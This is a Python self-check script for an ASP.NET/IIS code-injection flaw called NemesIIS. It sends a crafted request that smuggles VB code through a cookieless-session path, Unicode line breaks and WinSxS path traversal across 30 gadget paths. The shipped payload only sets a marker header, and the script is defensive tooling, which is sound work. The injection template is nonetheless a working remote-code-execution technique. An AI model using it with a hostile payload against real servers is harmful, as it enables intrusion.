#!/usr/bin/env python3
"""NemesIIS (CVE-2026-142748) susceptibility check, in Python.

Author: Zeev Glozman

Sends the request shape seen in in-the-wild NemesIIS scanning (December
2026), with a BENIGN payload. The injected static constructor only sets a response header
carrying a random token and ends the response.

Unlike Check-NemesIIS.ps1 (which runs on the host and lists the real WinSxS
folders), this runs over the network, so it can't see which gadget folders
exist. It tries 30 gadget paths seen in in-the-wild scanning, with the
most common one (unpatched Server 2019 / .NET 4.8) first. Therefore:

  VULNERABLE      marker header returned, so the injected code ran (certain)
  BLOCKED_BY_WAF  every try got a 403 from the WAF; the host itself wasn't tested
  NOT_CONFIRMED   no execution, but that is NOT proof of patching: the host
                  may lack every gadget path tried. Use Check-NemesIIS.ps1
                  on the host for a definitive negative.

To test the host and not the WAF, target the instance directly from inside
the VPC, keeping the site's Host header:

  nemesiis_check.py http://10.0.0.10 --host-header www.example.com   # direct to host
  nemesiis_check.py https://www.example.com --expect-block            # through the WAF

Side effects on a vulnerable host: one harmless App_Web_*.dll is compiled into
Temporary ASP.NET Files\\root for each successful try (it stops at the first by
default). Requests use UA "NemesIIS-SelfCheck/1.0". Only point this
at hosts you own.

Exit codes: 0 = not executed (BLOCKED_BY_WAF / NOT_CONFIRMED), 1 = VULNERABLE,
2 = usage/connection error. With --expect-block: 0 only if every target
returned BLOCKED_BY_WAF, else 1.
"""
from __future__ import annotations

import argparse
import random
import socket
import ssl
import string
import sys
import urllib.parse

UA = "NemesIIS-SelfCheck/1.0"
MARKER_HEADER = "X-ZeevEgg"

# Identical to $tpl in Check-NemesIIS.ps1 (verified byte-for-byte).
# %E2%80%A8 = U+2028 (VB line break), %E2%80%9C/%E2%80%9D = curly quotes (VB
# string delimiters), (X(A)) = cookieless-session path segment.
TPL = (
    "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8"
    "Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-ZeevEgg%E2%80%9D)=%E2%80%9C{token}%E2%80%9D%E2%80%A8"
    "r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8"
    "'/...//...//...//...//...//...//...//.../Windows/WinSxS/{gadget}/ssssssssssssssssssssssssssssssssssssssssss/.."
    "?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x"
)

# Gadget paths seen in in-the-wild scanning. 4.0.15744.161 (unpatched Windows
# Server 2019, .NET Framework 4.8) is tried first.
GADGETS = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08/default.aspx",
    "x86_netfx4-aspnet_webadmin_wizard_b03f5f7f11d50a3a_4.0.15744.161_none_d5294118d48108ce/wizard.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808/default.aspx",
]


def build_path(token: str, gadget: str) -> str:
    return TPL.format(token=token, gadget=gadget)


def new_token() -> str:
    return "".join(random.choices(string.ascii_lowercase, k=12))


def send_raw(target: str, path: str, host_header: str | None = None, insecure: bool = False, timeout: float = 30) -> str:
    """Write the request line verbatim over a raw (TLS) socket; return the response head."""
    u = urllib.parse.urlsplit(target if "://" in target else f"https://{target}")
    tls = u.scheme == "https"
    port = u.port or (443 if tls else 80)
    host = host_header or u.hostname
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {UA}\r\nAccept: */*\r\nConnection: close\r\n\r\n").encode("ascii")
    raw = socket.create_connection((u.hostname, port), timeout=timeout)
    try:
        s = raw
        if tls:
            ctx = ssl.create_default_context()
            if insecure:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(raw, server_hostname=host)
        s.sendall(req)
        data = b""
        while b"\r\n\r\n" not in data and len(data) < 65536:
            chunk = s.recv(8192)
            if not chunk:
                break
            data += chunk
        return data.decode("latin-1").split("\r\n\r\n", 1)[0]
    finally:
        raw.close()


def probe(target: str, gadget: str, **kw) -> tuple[str, bool]:
    """One try. Returns (status line, executed?)."""
    token = new_token()
    head = send_raw(target, build_path(token, gadget), **kw)
    lines = head.split("\r\n")
    executed = any(l.lower().startswith(MARKER_HEADER.lower() + ":") and l.split(":", 1)[1].strip() == token for l in lines[1:])
    return lines[0], executed


def check(target: str, gadgets: list[str], all_gadgets: bool = False, out=print, **kw) -> str:
    statuses = []
    executed_any = False
    for i, g in enumerate(gadgets, 1):
        status, executed = probe(target, g, **kw)
        statuses.append(status)
        ver = g.split("_b03f5f7f11d50a3a_")[1].split("_none_")[0]
        out(f"  try {i:2}  {g.split('_b03f5f7f11d50a3a_')[0]:36} {ver:16} -> {status}{'  [MARKER RETURNED: code executed]' if executed else ''}")
        executed_any |= executed
        if executed and not all_gadgets:
            break
        if " 403 " in status + " " and i == 1 and not all_gadgets:
            # The WAF blocks on the request shape, not the gadget: more tries add nothing.
            break
    if executed_any:
        return "VULNERABLE"
    if statuses and all(" 403 " in s + " " for s in statuses):
        return "BLOCKED_BY_WAF"
    return "NOT_CONFIRMED"


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("targets", nargs="+", help="URL or hostname, e.g. https://www.example.com or http://10.0.0.10")
    ap.add_argument("--host-header", help="Host header to send (default: the target's hostname)")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification (direct-to-IP https)")
    ap.add_argument("--gadget", action="append", help="DIR/FILE under WinSxS to try (repeatable); replaces the built-in list")
    ap.add_argument("--max-tries", type=int, default=len(GADGETS), help="maximum gadget paths per target (default: all)")
    ap.add_argument("--all", action="store_true", help="keep going after a hit (one compiled DLL per hit)")
    ap.add_argument("--dry-run", action="store_true", help="print the first request and exit")
    ap.add_argument("--expect-block", action="store_true", help="WAF test: one probe per target; exit 0 only if every target blocks it (403)")
    a = ap.parse_args(argv)

    gadgets = (a.gadget or GADGETS)[: 1 if a.expect_block else a.max_tries]
    if a.dry_run:
        print(f"GET {build_path(new_token(), gadgets[0])} HTTP/1.1")
        return 0
    worst = 0
    for t in a.targets:
        print(f"{t}" + (f"  (Host: {a.host_header})" if a.host_header else ""))
        try:
            verdict = check(t, gadgets, all_gadgets=a.all, host_header=a.host_header, insecure=a.insecure)
        except OSError as e:
            print(f"  VERDICT ERROR {e}")
            worst = max(worst, 2)
            continue
        print(f"  VERDICT {verdict}")
        if verdict == "VULNERABLE" or (a.expect_block and verdict != "BLOCKED_BY_WAF"):
            worst = max(worst, 1)
    return worst


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
